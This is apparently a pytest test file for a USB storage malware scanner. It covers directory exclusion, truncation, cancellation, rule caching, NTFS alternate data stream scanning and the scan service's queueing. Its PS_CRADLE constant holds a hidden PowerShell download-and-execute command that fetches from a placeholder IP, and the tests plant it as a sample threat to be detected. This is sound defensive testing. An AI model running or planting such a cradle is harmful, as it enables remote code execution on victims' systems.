"""Traversal, exclusion, truncation, cancellation, caching, ADS and service concurrency."""

from __future__ import annotations

import os
import sys
import threading
from pathlib import Path

import pytest

from usb_analyzer.core.events import DeviceEvent
from usb_analyzer.storage_scanner import scanner as scanner_module
from usb_analyzer.storage_scanner import signatures as signatures_module
from usb_analyzer.storage_scanner.analyzer import CancelToken, ScanLimits
from usb_analyzer.storage_scanner.scanner import ScanResult, is_excluded_dir_name, scan_path
from usb_analyzer.storage_scanner.service import StorageScanService
from usb_analyzer.storage_scanner.signatures import SignatureEngine

PS_CRADLE = b"powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a')\""


def _limits(**overrides: object) -> ScanLimits:
    base: dict[str, object] = {"authenticode_check": False, "host_av_enabled": False}
    base.update(overrides)
    return ScanLimits(**base)  # type: ignore[arg-type]


class _Sink:
    def __init__(self) -> None:
        self.events: list[DeviceEvent] = []
        self.lock = threading.Lock()

    def add(self, event: DeviceEvent) -> DeviceEvent:
        with self.lock:
            self.events.append(event)
        return event


def test_analysis_truncation_is_reported(tmp_path: Path) -> None:
    for i in range(12):
        (tmp_path / f"f{i:02}.txt").write_text(f"note {i}")
    (tmp_path / "zz_evil.ps1").write_bytes(PS_CRADLE)
    res = scan_path(tmp_path, signature_engine=SignatureEngine(), limits=_limits(analysis_limit=5))
    details = res.to_details()
    assert details["files_scanned"] == 13
    assert len(details["file_analyses"]) == 5
    assert details["files_analysis_truncated"] is True
    assert details["analysis_limit"] == 5
    # Worst-first ranking keeps the threat inside the truncated list.
    assert details["file_analyses"][0]["path"] == "zz_evil.ps1"
    assert any("truncat" in note for note in details["scan_notes"])


def test_max_files_cap_marks_scan_incomplete(tmp_path: Path) -> None:
    for i in range(10):
        (tmp_path / f"f{i}.txt").write_text("x")
    res = scan_path(tmp_path, signature_engine=SignatureEngine(), limits=_limits(max_files=4))
    assert res.truncated_by_max_files is True
    assert res.scan_complete is False
    assert res.classification != "clean"


def test_system_dirs_are_excluded_at_any_depth(tmp_path: Path) -> None:
    (tmp_path / "System Volume Information").mkdir()
    (tmp_path / "System Volume Information" / "a.ps1").write_bytes(PS_CRADLE)
    nested = tmp_path / "backup" / "old" / "$RECYCLE.BIN" / "S-1-5"
    nested.mkdir(parents=True)
    (nested / "b.ps1").write_bytes(PS_CRADLE)
    (tmp_path / "backup" / "keep.txt").write_text("ok")
    res = scan_path(tmp_path, signature_engine=SignatureEngine(), limits=_limits())
    assert [f.path for f in res.files] == ["backup/keep.txt"]
    assert res.excluded_count == 2
    assert set(res.excluded_paths) == {"System Volume Information", "backup/old/$RECYCLE.BIN"}
    assert res.to_details()["excluded_count"] == 2
    # Exclusions are surfaced, not silently folded into "clean".
    assert res.classification == "excluded"


def test_system_dir_name_matching_is_platform_aware() -> None:
    assert is_excluded_dir_name("System Volume Information")
    assert is_excluded_dir_name("$RECYCLE.BIN")
    assert not is_excluded_dir_name("Documents")
    assert is_excluded_dir_name("system volume information") is (os.name == "nt")


def test_cancellation_before_scan_is_not_clean(tmp_path: Path) -> None:
    for i in range(5):
        (tmp_path / f"f{i}.txt").write_text("x")
    token = CancelToken()
    token.cancel("device removed")
    res = scan_path(tmp_path, signature_engine=SignatureEngine(), limits=_limits(), cancel_token=token)
    assert res.cancelled is True
    assert res.cancel_reason == "device removed"
    assert res.scan_complete is False
    assert res.classification != "clean"
    assert res.to_details()["cancelled"] is True


def test_cancellation_mid_scan_stops_traversal(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    for i in range(20):
        (tmp_path / f"f{i:02}.txt").write_text("x")
    token = CancelToken()
    real = scanner_module._analyze_content
    calls = {"n": 0}

    def wrapped(*args: object, **kwargs: object):  # type: ignore[no-untyped-def]
        calls["n"] += 1
        if calls["n"] == 3:
            token.cancel("operator stop")
        return real(*args, **kwargs)  # type: ignore[arg-type]

    monkeypatch.setattr(scanner_module, "_analyze_content", wrapped)
    res = scan_path(tmp_path, signature_engine=SignatureEngine(), limits=_limits(), cancel_token=token)
    assert res.cancelled is True
    assert calls["n"] < 20
    assert res.classification != "clean"


def test_bundle_cache_is_bounded(tmp_path: Path) -> None:
    for i in range(signatures_module._BUNDLE_CACHE_MAX + 4):
        rules = tmp_path / f"r{i}"
        rules.mkdir()
        (rules / "x.yar").write_text(f'rule R{i} {{ strings: $a = "token{i}" condition: $a }}')
        SignatureEngine(rules_dir=rules)
    assert len(signatures_module._BUNDLE_CACHE) <= signatures_module._BUNDLE_CACHE_MAX


@pytest.mark.skipif(sys.platform != "win32", reason="NTFS alternate data streams are Windows-only")
def test_ntfs_alternate_data_stream_is_enumerated_and_scanned(tmp_path: Path) -> None:
    host = tmp_path / "notes.txt"
    host.write_text("benign visible content")
    try:
        with open(f"{host}:hidden.ps1", "wb") as stream:
            stream.write(PS_CRADLE)
    except OSError:
        pytest.skip("filesystem does not support alternate data streams")
    if scanner_module._enumerate_ntfs_alternate_streams(host) is None:
        pytest.skip("stream enumeration API unavailable")
    finding = scan_path(tmp_path, signature_engine=SignatureEngine(), limits=_limits()).files[0]
    assert "ntfs_alternate_data_stream" in finding.flags
    ads_match = next(m for m in finding.yara_matches if m["rule"] == "PowerShell_Download_Cradle")
    assert ads_match["alternate_data_stream"] == ":hidden.ps1"
    assert finding.classification == "suspicious"


def test_service_dedupes_and_bounds_queue(tmp_path: Path) -> None:
    release = threading.Event()
    started = threading.Event()
    calls: list[str] = []

    def slow_scanner(root: str) -> ScanResult:
        calls.append(root)
        started.set()
        release.wait(10)
        return ScanResult(root=root, files=[])

    sink = _Sink()
    vols = [tmp_path / f"v{i}" for i in range(4)]
    for v in vols:
        v.mkdir()
    service = StorageScanService(sink, scanner=slow_scanner, max_workers=1, max_queued=2)
    try:
        service.schedule("usb:a", str(vols[0]))
        assert started.wait(5)
        service.schedule("usb:a", str(vols[0]))  # duplicate: skipped
        service.schedule("usb:b", str(vols[1]))  # queued (2 active)
        service.schedule("usb:c", str(vols[2]))  # queue full: deferred
        release.set()
    finally:
        service.close()
    assert sorted(calls) == sorted([str(vols[0]), str(vols[1])])
    assert sum(e.event_type == "scan.started" for e in sink.events) == 2


def test_service_emits_scan_failed_on_crash(tmp_path: Path) -> None:
    def crashing(root: str) -> ScanResult:
        raise RuntimeError("scanner bug")

    sink = _Sink()
    with StorageScanService(sink, scanner=crashing) as service:
        service.schedule("usb:x", str(tmp_path))
    failed = [e for e in sink.events if e.event_type == "scan.failed"]
    assert len(failed) == 1
    assert failed[0].details["classification"] == "error"
    assert failed[0].details["scan_complete"] is False


def test_service_cancel_scans_signals_running_scan(tmp_path: Path) -> None:
    seen: dict[str, object] = {}
    started = threading.Event()

    def cooperative(root: str, cancel_token: CancelToken | None = None) -> ScanResult:
        started.set()
        assert cancel_token is not None
        for _ in range(500):
            if cancel_token.cancelled:
                break
            threading.Event().wait(0.01)
        seen["cancelled"] = cancel_token.cancelled
        return ScanResult(root=root, files=[], cancelled=cancel_token.cancelled, cancel_reason=cancel_token.reason)

    sink = _Sink()
    with StorageScanService(sink, scanner=cooperative) as service:
        service.schedule("usb:y", str(tmp_path))
        assert started.wait(5)
        assert service.cancel_scans(str(tmp_path), reason="device removed") == 1
    assert seen["cancelled"] is True
    done = [e for e in sink.events if e.event_type in ("scan.completed", "scan.failed")]
    assert done and done[-1].details.get("cancelled") is True
